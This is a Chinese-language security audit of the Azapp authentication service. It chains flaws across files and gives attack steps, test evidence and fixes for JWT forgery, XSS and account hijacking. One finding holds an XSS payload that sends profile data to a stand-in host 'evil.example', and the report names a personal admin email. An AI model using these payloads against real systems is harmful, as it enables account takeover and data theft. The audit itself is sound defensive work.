# Azapp 统一认证中心 —— 独立安全复审：跨文件漏洞链路与可利用性

> 复审人：security-auditor（独立对抗视角）｜范围：跨文件组合链路，不重复各文件审计员的逐文件问题清单
> 项目根：`C:\Users\阿泽Aza\Documents\Kaifa_venue\Linux\Html\AzappLogin`
> 行数统计口径：以 `read` 工具返回的 total 为准（`Get-Content .Count` 在部分 CRLF 文件上会少 3–5 行）

## 评级定义（本报告专用）

| 级别 | 定义 |
|---|---|
| **S0 阻断** | 无需前置条件或近乎无需（一次未认证请求 / 一次点击），即可导致管理员失陷、全量用户数据泄露或全网会话劫持 |
| **S1 高危** | 单一前置条件（一个普通账号、一次受害者点击、一次配置失误）即可导致账号接管、大规模数据/可用性失陷 |
| **S2 中危** | 需多步组合或特定部署形态，影响面受限 |
| **S3 低危** | 加固缺失、信息泄露、取证/运维卫生问题 |

## 0 覆盖清单

逐行读完（要求清单内全部 + 为跨文件对照额外读入）：

| 文件 | 行数 | 结论 |
|---|---|---|
| middleware/auth.js | 36 | 引入 `verifyToken` 从未使用 → JWT 与鉴权实际脱节；接受 `Authorization: Bearer` 当会话令牌（与 auth-json 不一致） |
| middleware/auth-json.js | 30 | **不校验用户 status**；纯会话查表，无 IP/UA 绑定（S1-02 链路关键一环） |
| middleware/auth-sqlite.js | 30 | 同上（t3 已覆盖 SQLite 侧） |
| middleware/admin-auth.js | 41 | 管理员 = 环境变量账号白名单，**大小写不敏感匹配**，注释示例诱导（S1-05） |
| middleware/security.js | 77 | 4 个限流器全部按 `req.ip` 计数，无 CSRF 中间件，CAPTCHA 中间件仅挂 register/login |
| utils/crypto.js | 58 | bcrypt cost 12、`randomInt` 生成验证码、SHA-256 存码 → 原语本身没问题 |
| utils/jwt.js | 78 | **JWT_SECRET 三重占位回退**（S0-01 源头）；`generateAccessToken/generateRefreshToken/verifyToken` 全是死代码 |
| utils/captcha.js | 87 | 数学题**答案题目一起下发** → 脚本 100% 可解，实际零防护（S1-04 攻击面） |
| utils/email.js | 116 | 无 CRLF/头注入面（见 §3 已排查）；每封邮件同步读盘转 base64 |
| utils/image-to-base64.js | 17 | 每次发信同步读 PNG（可删） |
| routes/auth.js | 587 | MySQL 分支：**零限流、零 CAPTCHA、密码≥6**；但 refresh 反而校验 status 且轮换 RT（对照物） |
| routes-json/auth.js | 792 | 生产分支：头像上传扩展名可控（S1-03）、`/refresh` 语义（S1-02）、`GET /oauth/login` 免密兑换（S1-01）、邮箱不唯一（S1-05） |
| routes-json/oauth.js | 432 | 错误页未转义（S0-02）、scope 不白名单、`/revoke` 空实现（S2-01） |
| routes-json/admin.js | 441 | 封禁/重置密码/吊销会话都在**同一认证域**上（S0-02 的利用终点） |
| routes-json/clients.js | 183 | 无归属字段 + 重置/吊销无属主校验（与 oauth.md S0-02 同一根因，本文只取"链路放大器"角度） |
| server.js | 46 | 无 helmet/无限流/`json()` 无体积上限；**DEPLOYMENT.md 指向的就是它**（S2-03） |
| server-sqlite.js | 34 | 无 CORS/安全头 |
| server-json.js | 130 | helmet 但 **CSP 关闭**；trust proxy 仅显式配置才生效（S1-04） |
| server-frontend.js | 45 | 静态服务 + `/api` 反代；**用自己的 req.ip 覆盖 X-Forwarded-For**（S1-04）；零安全头（S0-02/S1-03） |
| start-all.js | 39 | 同启 8001+3001 |
| .env.example | 41 | `JWT_SECRET` 占位值公开；`TRUST_PROXY=false`；`COOKIE_SECURE=false`、`SAME_SITE=lax` |
| .env | 24 | **JWT_SECRET 就是公开占位值**；含真实 SMTP 授权码、DB 口令、管理员邮箱（脱敏见 §5） |
| package.json | 37 | 依赖与代码实际使用基本一致（mysql2/better-sqlite3 见 core.md S1-03） |
| package-lock.json | 1544 | 已锁版本（extracted），`npm audit` 端点不可用（§5） |
| data/users.json | 30 | 2 条真实记录；**id 1（管理员）`password_hash` 是 `{}`** → 密码登录恒失败 |
| data/sessions.json | 44 | **3 条明文 session_token + refresh_token（含管理员）** |
| data/clients.json | 46 | 2 个真实客户端；`azmusic` 的 redirect_uri 含 4 条通配（S1-01） |
| data/authorization_codes.json | 1 | `[]` |
| data/email_verifications.json | 1 | `[]` |
| data/user_logs.json | 310 | 26 条真实日志：含 email、account、IP、UA（§S3-01） |

跨文件对照额外读入（非本文职责，仅取交叉语义）：`models-json/{db,User,Session,Client,AuthorizationCode,EmailVerification,OAuthAuthorization,UserLog}.js`、`models/Session.js`、`models-sqlite/Session.js`、`config/database.js`、`public/{login,admin,index}.html`（仅 grep 渲染/跳转 sink）、`DEPLOYMENT.md`、`backend.log`、`frontend.log`、`.gitignore`、`test/test-data/users.json`。

**未逐行**（职责属 t2/t3，避免重复）：`models/` 其余 3 个、`models-sqlite/` 其余 3 个、`routes-sqlite/auth.js`、`config/database-sqlite.js`、`database_schema.sql`、`openapi.yaml`。

**交叉引用**：本文所有链路都对应队友已记录的**单文件症状**，我标注了 ID；本文只写"链路如何拼成、能否利用、怎么最小修复、为什么单文件看不见"。

---

## 1 发现（跨文件链路，按 S0/S1/S2/S3 排序）

### [S0-01] 三处公开占位 JWT 密钥 × 无状态 token 校验 × "资源服务器本地验签"契约 → 任意用户 PII + 任意 scope，未认证可直接利用

**评级：S0 阻断 ｜ 可利用性：可直接利用（实测 HTTP 200）**

**位置（三处必须同时成立，分属三个文件）**
- `utils/jwt.js:5` — `const JWT_SECRET = process.env.JWT_SECRET || 'your-secret-key-change-in-production';`
- `.env:15` / `.env.example:9` — 实际生效值就是 `your_jwt_secret_key_here_change_this_in_production`（另一个公开占位值）
- `routes-json/oauth.js:241-258` — `/api/oauth/userinfo` 只做 `verifyOAuthAccessToken(token)` → `User.findById(payload.sub)`
- `utils/jwt.js:47-56` — `verifyOAuthAccessToken` 只要求 payload 有 `iss`/`aud` 字段存在，**不校验 iss 取值、不校验 aud 归属、不查库、无 jti 黑名单**
- `utils/jwt.js:27-31` — 设计注释自述「免查库验证，资源服务器可直接解析」（这正是放大面）

**链路**
`utils/jwt.js` 的密钥回退 × `.env` 恰好是占位值 × `oauth.js` 的无状态 userinfo × 注释承诺的下游本地验签 —— 单独看每一处都只是"配置/卫生问题"，拼起来是"任何人都能签发一个对任意用户、任意权限有效的 access_token"。

**攻击步骤**
1. 用公开占位值 `your_jwt_secret_key_here_change_this_in_production` 本地 HS256 签一枚 `{sub:"1000000", aud:"azmusic", scope:"read read_email read_phone admin", iss:"azapp-auth", exp:+1h}`，无需任何账号。
2. `GET /api/oauth/userinfo` 带 `Authorization: Bearer <伪造token>` → 返回该任意用户的 `account/nickname/avatar/email/phone/status/created_at`；`sub` 从 `1000000`（`models-json/User.js:7` 的 `UID_BASE`）顺序递增即可批量拉全量用户 PII，不存在的 id 返回 404 充当枚举 oracle。
3. 同一枚 token 对任何"按注释做本地验签"的下游资源服务器（azkpop/azmusic 及其后续接入方）同样有效，而且带 `admin` scope → 下游若按 scope 授权即整站越权。

**实测证据（隔离实例，`DATA_DIR` 指向 %TEMP%，未触碰项目 data/）**
```
run1 (cwd=项目根, .env 生效):  secret=your_jwt_secret_key_here_change_this_in_production => ACCEPTED sub=1000000 aud=azmusic scope=read read_email read_phone admin
run2 (cwd=%TEMP%, 无 .env 回退): secret=your-secret-key-change-in-production                     => ACCEPTED sub=1000000 aud=azmusic scope=read read_email read_phone admin

GET /api/oauth/userinfo  (无 cookie、无登录、仅伪造 Bearer)
HTTP 200
{"id":1000000,"account":"victim","nickname":"Victim","avatar_url":null,
 "email":"victim@example.com","phone":"13800138000","status":1,"created_at":"..."}
```

**最小修复方向**
1. 启动即 fail-fast：`utils/jwt.js:5` 删除 `||` 回退，改为 `if (!process.env.JWT_SECRET || process.env.JWT_SECRET.length < 32) throw`；同时轮换 `.env` 中的密钥（现有 token 全部作废）。
2. 验签收紧：`verifyOAuthAccessToken` 增加 `{ algorithms:['HS256'], issuer: OAUTH_ISSUER }`，并校验 `payload.aud` 必须是库中 `active` 客户端（一次 `Client.findByClientId`，O(1)）。
3. 下游契约改为"必须调 `/api/oauth/userinfo`"或"用 JWKS + 独立密钥签名"，禁止把"本地验签"写进接入文档。

**为什么单文件审计会漏**
- 审计 `utils/jwt.js` 的人只能写"硬编码回退了弱密钥"（S2 级配置项），无法证明"能拿到什么"；
- 审计 `routes-json/oauth.js` 的人看到 `jwt.verify(...)` + `iss/aud` 判断，会认为"OAuth token 校验已实现"（oauth.md 的 S2-06 确实只把它评为"判定过弱"）；
- 只有把 `.env:15` 的字面值与 `.env.example:9`、`utils/jwt.js:5` 的另一个字面值同时对上，并知道 `verifyOAuthAccessToken` 的宽松度，才能得出"可伪造"而非"配置不当"。
- 附带认知陷阱：`generateAccessToken/generateRefreshToken/verifyToken`（`utils/jwt.js:11-25`）是**死代码**，唯一活着的 JWT 路径就是这条可伪造的 OAuth 路径；"JWT 双令牌认证"只存在于 README/DEPLOYMENT，审计员容易先入为主地以为 JWT 是鉴权主路径。

---

### [S0-02] 认证主域反射型 XSS（错误页未转义）× CSP 全站关闭 × 后台与 API 同源 → 一次点击 = 全站 API 权限（管理员则为全网接管）

**评级：S0 阻断 ｜ 可利用性：可直接利用（实测原始 `<script>` 反射；受害者需点一次链接）**

**位置**
- `routes-json/oauth.js:55` — `getErrorPage('应用不存在', \`client_id: ${client_id}\`)`（**未转义拼接**）
- `routes-json/oauth.js:58` — `getErrorPage('重定向地址未授权', \`redirect_uri: ${redirect_uri}\`)`（**未转义拼接**）
- `routes-json/oauth.js:358-363` — `getErrorPage()` 直接把 title/message 插进 HTML（对照：同文件 `renderConsentPage` 的 `escapeHtml` 用得很规范 → 说明是"漏了一处"而非"没有机制"）
- `server-json.js:32-36` — `helmet({ contentSecurityPolicy: false, ... })`，**内联脚本无任何拦截**
- `server-frontend.js:16,41-45` — 静态站点转发到同一源，零安全头（无 CSP / 无 nosniff / 无 X-Frame-Options）
- `routes-json/admin.js:14` + `public/admin.html` — 管理后台与 `/api/admin/*` 同在认证域

**链路**
OAuth 错误页的反射 sink × API 服务的 CSP 被显式关闭 × 后台页面与 API 同源（不需要 CORS、不需要 SameSite=None、cookie 是 HttpOnly 也照样被"代为使用"）× `refresh` 不轮换（S1-02）使一次 XSS 可换长期凭据。

**攻击步骤**
1. 构造链接：`https://<auth域>/api/oauth/authorize?response_type=code&client_id=<script>…</script>&redirect_uri=http://x`（或更自然地把载荷放 `redirect_uri`，配真实 `client_id=azmusic` 触发第二条分支）。
2. 受害者（普通用户或管理员）点击 → 页面 400/404 但响应体是 `text/html` 且含未转义 `<script>` → 脚本在**认证主域**执行。
3. 脚本用 `fetch('/api/admin/users?pageSize=100', {credentials:'include'})` 直接读全量用户 / `POST /api/admin/users/<id>/reset-password` 重置任意账号密码 → 登录接管；普通用户则 `PUT /api/auth/profile`、`/api/oauth/my-apps`、`POST /api/clients` 全可用；顺手 `fetch('/api/auth/refresh')` 把会话续到 30 天后。

**实测证据（隔离实例，未认证）**
```
GET /api/oauth/authorize?response_type=code&client_id=%3Cscript%3E...%3C%2Fscript%3E&redirect_uri=http%3A%2F%2Fx
HTTP/1.1 404 Not Found
（无 Content-Security-Policy 响应头）
<body><h1>应用不存在</h1><p>client_id: <script>fetch("/api/auth/profile",{credentials:"include"})
 .then(r=>r.text()).then(t=>fetch("https://evil.example/?d="+encodeURIComponent(t)))</script></p></body>
```

**最小修复方向**
1. `routes-json/oauth.js:55,58` 改成 `escapeHtml(...)`（同文件 428 行已有该函数），一行一处；顺带把 359-362 的 `title` 也走 `escapeHtml`。
2. `server-json.js:33` 打开 CSP（`default-src 'none'; frame-ancestors 'none'`），并给 `server-frontend.js` 加 helmet（与 oauth.md S0-03 / ui.md S3-09 同一修复点，可一次改完）。
3. 纵深：XSS 命中后应"拿不到长期凭据"——即 S1-02 的 refresh 轮换 + 撤销（见下）。

**为什么单文件审计会漏**
- oauth 审计员能看出"未转义"（oauth.md S0-03），但**无法说出影响**：需要知道"后台页面在同一源"、"API 服务把 CSP 关了"、"cookie 是 HttpOnly 所以必须借同源 fetch"这三件跨文件事实；
- core 审计员看到 `contentSecurityPolicy: false` 只会写"纯 API 放宽 CSP 合理"（server-json.js:31 的注释就是这么自我辩解的）；
- ui 审计员发现"四个页面无 CSP/无安全头"（ui.md S3-09），但页面里没有可注入的反射 sink，会评成 S3 加固项。三个"S3/S2 级"判断拼起来才是 S0。

---

### [S1-01] 授权码 = 完整会话：10 分钟 code 经免 `client_secret` 的 GET 兑换口直接变成 7 天会话，且无 PKCE、`state` 从不校验、真实客户端带通配回调

**评级：S1 高危 ｜ 可利用性：需前置条件（拿到一次 code，或让受害者点一次链接）**

**位置**
- `routes-json/auth.js:729-790` — `GET /api/auth/oauth/login`：**无需登录、无需 client_secret**，消费授权码即 `createSessionForUser` + `setAuthCookies`，并且响应体 `data.token`/`data.refreshToken` 把令牌再回吐一遍（`777-785`）
- `routes-json/oauth.js:163-235` — 标准 `/token` 端点（要求 secret + 只发 1 小时/7 天 JWT）→ 与上面形成"两条兑换通道、安全等级差一个数量级"
- `models-json/AuthorizationCode.js:4,48-91` — code TTL 600s、单次使用、**无 `code_verifier` 参数**（全链路无 PKCE）
- `models-json/Client.js:57-72` — redirect_uri 通配：`uri.endsWith('/*')` 时按前缀放行
- `data/clients.json:29-36` — `azmusic` 真实白名单含 `https://azmusic.azayu.top/*`、`http://azmusic.azayu.top/*`、`https://localhost/*`、`http://localhost/*`
- `routes-json/oauth.js:42-84,124,147` — `state` 全程透传但**从不校验**

**链路**
code 在 URL 里（nginx access log / Referer / 浏览器历史 / WebView 可读）× 通配回调让"任意路径、明文 http、任意 localhost 应用"都能接收 code × 免 secret 兑换口把 code 直接升级成**本服务会话**（不只是给第三方的 token）× `state` 不校验使"授权码注入/登录 CSRF"成立。

**攻击步骤**
1. 取 code：① 从 `azmusic` 的 `http://azmusic.azayu.top/*`（明文 http）或 `https://localhost/*`（本机任意进程可监听 443）截获；② 或直接在受害者浏览器里做 code 注入——自己完成一次授权拿到 `?code=X&state=Y`，再把该回调 URL 投递给受害者（`state` 不被校验，应用无从区分）。
2. 兑换：`GET /api/auth/oauth/login?code=X&client_id=azmusic&redirect_uri=<白名单内地址>`（不需要 client_secret，也不需要任何账号）→ 响应 `Set-Cookie: session_token=…`。
3. 用该会话读 `GET /api/auth/profile`、`PUT /api/auth/profile`、`GET /api/oauth/my-apps`，并 `POST /api/auth/refresh` 把 30 天窗口续满；若受害者本身是管理员，同一 cookie 直接打 `/api/admin/*`。

**最小修复方向**
1. 删除 `GET /api/auth/oauth/login`（`routes-json/auth.js:729-790`）：第一方应用改走 `/token` + 服务端会话交换；若必须保留，改为 `POST` + 要求 `client_secret`（或一次性 `state` 绑定的服务端 nonce）。
2. 给 `Client.validateRedirectUri`（`models-json/Client.js:63-71`）去掉 `/*` 通配（或只允许 `https` + 固定单一路径），并清理 `data/clients.json` 里的 4 条通配。
3. 授权码加 PKCE（`code_challenge`/`code_verifier`），`state` 在会话侧一次性校验。

**为什么单文件审计会漏**
- oauth 审计员把它归为"无 PKCE + 存在免 secret 兑换口"（oauth.md S1-01），仍是 OAuth 协议视角；
- auth.js 审计员看到的是"给第一方应用省一步的便利端点"（routes-json-auth.md S1-4 只写到"GET 签发 Cookie、无 CSRF、回吐 token"）；
- 真正的杠杆是**两个文件相减**：`/token` 收 1 小时 JWT 且要 secret，`/oauth/login` 白送 7 天会话且不要 secret；再加 `data/clients.json` 的真实通配项，才构成"截一次 code = 拿一个完整登录态"。

---

### [S1-02] 封禁全链路失效：管理端"封禁"只改一个字段，会话层与刷新层都不看它，刷新还会无限续期 → 封禁 = 装饰

**评级：S1 高危 ｜ 可利用性：可直接利用（被封禁者零成本维持全部权限，最多 30 天一轮回）**

**位置**
- `routes-json/admin.js:166-200` — 封禁只做 `User.updateStatus(id, 0)`
- `middleware/auth-json.js:10-21` — 只查 session 存在与过期，**不查 `user.status`**
- `middleware/admin-auth.js:29-38` — 管理员鉴权**复用** auth-json → 被封禁的**管理员**照样能封人/重置密码/删用户
- `routes-json/auth.js:654-704` — `/refresh`：`661` 查 refresh row、`674` 只查用户存在（不查 status）、`682-691` 用**同一个 refresh_token** 建新行并把 `refresh_expires_at` 重置为 now+30d
- `models-json/Session.js:17,32-35` — `refresh_expires_at` 由调用方随意给；`findByRefreshToken` 不看 status
- **对照物**：`routes/auth.js:355-358`（MySQL 版 refresh **校验 status**）与 `360-373`（**轮换 refresh token**）、`middleware/auth.js:27-29`（MySQL 中间件校验 status）

**链路**
"封禁"写进 `users.json` × 会话中间件不读它 × 刷新中间件不读它 × 刷新还把过期时间往后推 —— 四者叠加使封禁从"立即生效"退化为"永不生效"。而且**同一仓库的另外两套实现是正确的**，证明这是 JSON 分支的语义漂移，不是有意设计。

**攻击步骤**
1. 正常登录一次，保存 `session_token` 与 `refresh_token`（或从 `data/sessions.json`/备份拿到，见 S2-02）。
2. 被管理员封禁后，仍可对任意受保护端点发请求（`auth-json` 不看 status）；7 天会话到期也没有关系。
3. 周期调用 `POST /api/auth/refresh` → 每次拿到新会话且窗口重置为 30 天 → 无限期维持；被封禁的管理员同样能继续调 `/api/admin/users/:id/status`、`reset-password`。

**最小修复方向**
1. `middleware/auth-json.js:21` 前加一次 `User.findById(session.user_id)` 并校验 `status === 1`（与 `middleware/auth.js:22-29` 对齐）；`admin-auth.js` 随之自动生效。
2. `routes-json/auth.js:674` 之后补 status 校验；`682-691` 改为轮换 refresh token（新值入库、旧值失效），并且 `refresh_expires_at` 用**绝对上限**（如 `created_at + 30d`）而不是每次 now+30d。
3. 封禁时顺带 `Session.deleteByUserId(id)`（admin.js:182 后一行），让"封禁"当场断线。

**为什么单文件审计会漏**
- 审 `middleware/auth-json.js` 的人会说"这是会话中间件，status 是业务层的事"；
- 审 `routes-json/auth.js` 的人只看到"refresh 有轮换（新 session token）、有 refresh 过期检查"，读起来像是最佳实践；
- 审 `models-json/Session.js` 的人只会说"`refresh_expires_at` 支持独立过期"，听起来是加分的；
- 只有把三处 + "`admin.js` 的封禁只改一个字段" + "MySQL 版做对了" 放在一起，才能判定"封禁无效"而不是"各层各司其职"。

---

### [S1-03] 头像上传：扩展名取自攻击者文件名 × Content-Type 由攻击者伪造 × 上传目录被前端源静态托管 → 同源存储型 XSS（实测 `text/html`）

**评级：S1 高危 ｜ 可利用性：需前置条件（一个普通账号 + 一次受害者点击）**

**位置**
- `routes-json/auth.js:30-36` — `filename: ext = path.extname(file.originalname)`，文件名 `avatar_${userId}_${Date.now()}${ext}`
- `routes-json/auth.js:41-47` — `fileFilter` 只比对 `file.mimetype`（**客户端完全可控的请求头**）
- `routes-json/auth.js:28` — 白名单仅 4 个 image MIME（对伪造的 Content-Type 无任何约束力）
- `server-frontend.js:16` — `express.static(public)` → `/uploads/avatars/*` 与登录页、后台**同源同端口**
- `server-frontend.js:41-45` — 前端服务无 helmet（无 CSP / 无 `X-Content-Type-Options`）
- `server.js:25` — MySQL 入口同样静态托管 `public/`（同一批文件）

**链路**
"校验 mimetype"这种"看起来有白名单"的写法 × 扩展名来自文件名 × 落盘目录恰好被**认证前端源**静态托管 × 该源没有任何 CSP → 攻击者可以用 `Content-Type: image/png` 上传一个 `.html`，然后拿到一个**在认证主域执行的页面**。与 `apps.html` 的客户端字段 XSS（ui.md S1-01）是两条独立 sink：修一条不修另一条，风险依旧。

**攻击步骤**
1. 注册任意账号（CAPTCHA 可脚本求解，见 S2-05）→ 拿到会话。
2. `POST /api/auth/avatar`，`-F "avatar=@payload.html;filename=x.html;type=image/png"` → 响应 `{"avatarUrl":"/uploads/avatars/avatar_1000001_<ts>.html"}`（落盘成功）。
3. 把 `https://<前端域>/uploads/avatars/avatar_1000001_<ts>.html` 投给受害者 → 浏览器按 `text/html` 渲染并在认证域执行脚本（其后果同 S0-02：同源 fetch 全站 API、管理员则接管后台）。

**实测证据（隔离实例；上传文件已删除，`public/uploads/avatars/` 恢复为空）**
```
upload response: {"success":true,"message":"头像上传成功",
  "data":{"avatarUrl":"/uploads/avatars/avatar_1000001_1797006437670.html"}}
GET /uploads/avatars/avatar_1000001_1797006437670.html   (经 server-frontend 静态服务)
HTTP/1.1 200 OK
X-Powered-By: Express
Content-Type: text/html; charset=UTF-8
Content-Length: 39        <- 内容是 <script>alert(document.domain)</script>
```

**最小修复方向**
1. `routes-json/auth.js:33` 不要用 `path.extname(originalname)`：按**真实嗅探结果**（`file-type` 读 magic bytes）决定扩展名，或干脆固定 `.webp/.jpg` 由服务端转码；`fileFilter` 同步改用嗅探结果而非 `file.mimetype`。
2. `server-frontend.js:16` 对上传目录单独设置 `Content-Type: application/octet-stream` + `Content-Disposition: attachment`（`express.static` 的 `setHeaders`），并给整站加 helmet + CSP。
3. 头像改存**独立域名/独立路径前缀**（如 `uploads.example.net`），让 XSS 不同源于认证域。

**为什么单文件审计会漏**
- `routes-json-auth.md` S1-1 抓到了"任意类型文件落盘"，但它是"上传端点"视角，最多评"文件类型绕过"；
- `ui.md` S3-09 抓到了"静态服务无安全头"，但页面内没有 sink，只能评 S3；
- `core.md` 看到 `express.static` 认为正常；
- 三段分属三个人三条 S1/S3，**没人把它们连成"同源可执行页面"**，而"同源"才是这一条的致命处（HttpOnly 挡不住同源 fetch）。

---

### [S1-04] 限流与审计 IP 双重失效：代理链把"每 IP"变成"全站一个桶"，且**打开 TRUST_PROXY 也修不好**

**评级：S1 高危 ｜ 可利用性：可直接利用（实测第 11 次请求 429；10 请求/分钟即可打满全站登录）**

**位置**
- `server-frontend.js:32-37` — `onProxyReq: proxyReq.setHeader('x-forwarded-for', req.ip)`：用**自己的** peer 地址覆盖客户端 XFF，而它自身没开 `trust proxy` → 注入的是 nginx 的地址
- `server-json.js:23-29` — 只有显式配置才 `app.set('trust proxy', …)`；`.env:6` 是 `TRUST_PROXY=false`
- `middleware/security.js:7-46` — 4 个限流器全部用默认 keyGenerator（`req.ip`）
- `routes-json/auth.js:60-66`、`routes-json/admin.js:187,259,294,…` — 审计日志同样取 `req.ip`
- `.env.example:22-23` — 文档建议"反向代理后设 true"，但按此设置**仍然错**（见下）

**链路**
浏览器 → nginx（XFF=真实IP）→ `server-frontend`（**用自己的 peer=nginx 的 IP 覆盖 XFF**）→ `server-json`（trust proxy 默认 false，`req.ip`=socket=127.0.0.1）。两跳各自"看起来合规"，合起来：后端看到的永远是内网地址，限流桶恒为 1 个，审计日志的 IP 永远是代理地址。
即使按 `.env.example` 打开 `TRUST_PROXY=true`，`server-json` 只能读到 `server-frontend` **覆盖后**的 XFF（nginx 地址）——桶还是 1 个。这是本文与 core.md S1-02 的差异点：**不是"忘记开 TRUST_PROXY"，而是前端代理主动销毁了客户端 IP**。

**攻击步骤**
1. 观察：`POST /api/auth/login` 的限流是 `max=10/min`（`middleware/security.js:18-24`），但键只有一个。
2. 攻击者用 10 个无意义请求（哪怕全被 CAPTCHA 拦下也算数）打满 60 秒桶 → 全网所有用户的登录、`/send-code`（3/min 桶）、`/register`（5/min 桶）全部 429，可持续打。
3. 同一缺陷让"按 IP 的取证与封禁"失真：`data/user_logs.json` 里的 `ip_address` 是代理地址，`middleware/security.js` 的账户锁定又只按账号 → 撞库/枚举事后无法归因。

**实测证据（隔离实例；11 次请求各伪造不同 `X-Forwarded-For`）**
```
req#1..req#10 xff=10.0.0.1..10  => 400  {"message":"请完成验证码校验"}
req#11         xff=10.0.0.11    => 429  {"message":"登录尝试过于频繁,请稍后再试"}   <-- 桶是共享的
服务端 stderr：
ValidationError: The 'X-Forwarded-For' header is set but the Express 'trust proxy' setting is false (default).
code: 'ERR_ERL_UNEXPECTED_X_FORWARDED_FOR'
```

**最小修复方向**
1. `server-frontend.js:32-37` 改为**透传**而非覆盖：`proxyReq.setHeader('x-forwarded-for', (req.headers['x-forwarded-for'] ? req.headers['x-forwarded-for'] + ',' : '') + (req.socket.remoteAddress || ''))`，并给 `server-frontend` 自身 `app.set('trust proxy', 1)`（因为它确实在 nginx 后面）。
2. `server-json.js:23` 改为无条件 `app.set('trust proxy', true)`（仅当监听 127.0.0.1 时安全）；`.env:6` 删掉 `TRUST_PROXY=false` 这个默认陷阱。
3. 限流 key 显式化：`keyGenerator: req => req.ip`，并把 `loginLimiter` 拆成"按 IP"+"按账号"双桶，避免全站共享单点。

**为什么单文件审计会漏**
- core.md S1-02 已经指出"共用一个桶、真实 IP 丢失"，但归因为"`TRUST_PROXY=false` 没开"——按它的建议改完仍然失效；
- 审 `server-frontend.js` 的人看到 `setHeader('x-forwarded-for', clientIp)` 会认为"我在帮忙传真实 IP"（注释也是这个意思）；
- 审 `middleware/security.js` 的人看到 4 个限流器配置齐全，会直接给"已实现限流"的结论。
- 只有把两跳的 `req.ip` 语义 + express-rate-limit 的 keyGenerator 一起推演，才知道"开了也白开"。

---

### [S1-05] 管理员身份判定落在"可自注册的账号名"上；且邮箱不唯一 + `findByEmail` 取首条 = 邮箱预占劫持

**评级：S1 高危 ｜ 可利用性：需前置条件（`ADMIN_ACCOUNTS` 按注释示例配置；邮箱预占劫持需受害者尚未绑定邮箱）**

**位置**
- `middleware/admin-auth.js:8-11,19-24` — 管理员 = `user.role==='admin' || user.is_admin===true || ADMIN_ACCOUNTS.includes(user.account.toLowerCase())`
- `middleware/admin-auth.js:6` — 注释示例 `ADMIN_ACCOUNTS=1325109145@qq.com,admin`（**把可注册的普通账号名写进管理员白名单**）
- `models-json/User.js:71-74` — `exists(account)` 是**区分大小写**的精确比较，而管理员判定是**不区分大小写**
- `routes-json/auth.js:135-145,156` — 注册只校验 `account` 正则（`^[a-zA-Z0-9_]+$`，不含 `@`）、`email` 可选且**不校验邮箱唯一性**
- `routes-json/auth.js:385` + `models-json/User.js:21-25` — `login-with-code` 用 `findByEmail(email)` = 数组 `find`，**返回第一条匹配**
- `routes-json/auth.js:395-401` — 验证码注册时 `account = email`（account 与 email 两个登录命名空间互不排斥）
- `data/users.json:4` — 真实管理员记录的 `account` 与 `email` 都是同一个 QQ 邮箱（该账号即由这条路创建）

**链路 A（管理员身份劫持）** 环境变量白名单 × 注释示例诱导把 `admin` 写进去 × 账号名可自注册 × 唯一性检查区分大小写而判定不区分大小写 → 谁先注册 `admin`（或 `ADMIN`/`Admin`）谁就是平台管理员，且**无需任何漏洞利用**。
**链路 B（邮箱预占劫持，pre-hijacking）** 注册不校验邮箱唯一 × 验证码登录按"第一条 email 匹配"取用户 → 攻击者先用受害者邮箱占位注册一个自己的账号，之后受害者用该邮箱收码登录，落进的是**攻击者的账号**，受害者上传的资料/绑定的手机全部归攻击者；攻击者随后可用自己的邮箱通道继续操作该账号。

**攻击步骤（A）**
1. 若运维按 `admin-auth.js:6` 的注释示例配置 `ADMIN_ACCOUNTS=…,admin`，攻击者注册 `account=admin`（密码只需字母+数字≥8，CAPTCHA 可脚本求解）。
2. 登录后 `GET /api/admin/stats` 直接返回数据 → `adminMiddleware` 通过（`user.account` 命中白名单）。
3. 用 `POST /api/admin/users/:id/reset-password` 重置任意账号（含真正的管理员 `1325109145@qq.com`）→ 密码登录接管；`GET /api/admin/users` 导出全量 PII。

**攻击步骤（B）**
1. 攻击者注册：`account=attacker1, email=victim@example.com`（注册只查 `account` 唯一，`email` 不查）。
2. 受害者用 `POST /api/auth/send-code` + `login-with-code` 登录（`findByEmail` 返回攻击者那条，因为它在数组里更早）。
3. 受害者在"自己的"账户里补资料/改密码/上传文件 → 全部写进攻击者的账号；受害者本人永远无法注册该邮箱（`account` 唯一性与 `email` 复用并存）。

**最小修复方向**
1. `middleware/admin-auth.js:19-24`：管理员只认 `user.role === 'admin'`（删掉 `ADMIN_ACCOUNTS` 分支），或把白名单换成**用户 ID**；同时删掉 :6 的注释示例。删这一处同时关掉链路 A。
2. `routes-json/auth.js:156` 增加邮箱唯一性预检（`User.findByEmail(email)` 已存在即拒绝），并让 `User.exists` 与 `findByAccount` 统一大小写口径（`account.toLowerCase()`）。
3. `models-json/User.js:21-25` 明确"邮箱必须唯一"后，`findByEmail` 的"取首条"才不再是隐患；配合一次性数据迁移去重。

**为什么单文件审计会漏**
- core.md S2-04 已经指出"管理员来自环境变量白名单、且是个人邮箱"，但它只评 S2（配置风格问题），因为看不出"白名单里的名字可被自注册"；
- 审 `middleware/admin-auth.js` 的人不会去看 `models-json/User.js` 的 `exists()` 是否区分大小写，也不会去读注册路由的允许字符集；
- 审注册路由的人不会联想到"email 不唯一 + `login-with-code` 用 find 首条"会变成账号劫持；`routes-json-auth.md` S2-5 只写到"email 与 account 是两个不互斥的命名空间"。
- 三条需要三份文件交叉才能拼出「注册一个账号名 = 拿到管理员」和「占一个邮箱 = 劫持受害者」。

---

### [S2-01] "撤销"有三个入口、三种语义，且没有一种能真正收回已签发的 token

**评级：S2 中危 ｜ 可利用性：需前置条件（已泄露 token/code）**

- `routes-json/oauth.js:291-295` — `POST /api/oauth/revoke` **直接 `return res.json({revoked:true})`，不落任何状态**（假撤销）
- `routes-json/oauth.js:315-355` — `revoke-app` 撤一个应用，却执行 `Session.deleteByUserId(req.userId)`（`340`）→ **把用户全站所有会话一起踢掉**（`oauth.md` S2-05 与 `ui.md` S2-05 都记录了这一现象）
- `utils/jwt.js:39` — `jti` 生成了但**从不入库**，`verifyOAuthAccessToken` 无黑名单 → token 只能用到期（`remember` 时 7 天）
- `models-json/Session.js` — 会话与 `client_id` 无任何关联字段 → 无法"只撤某应用的登录态"

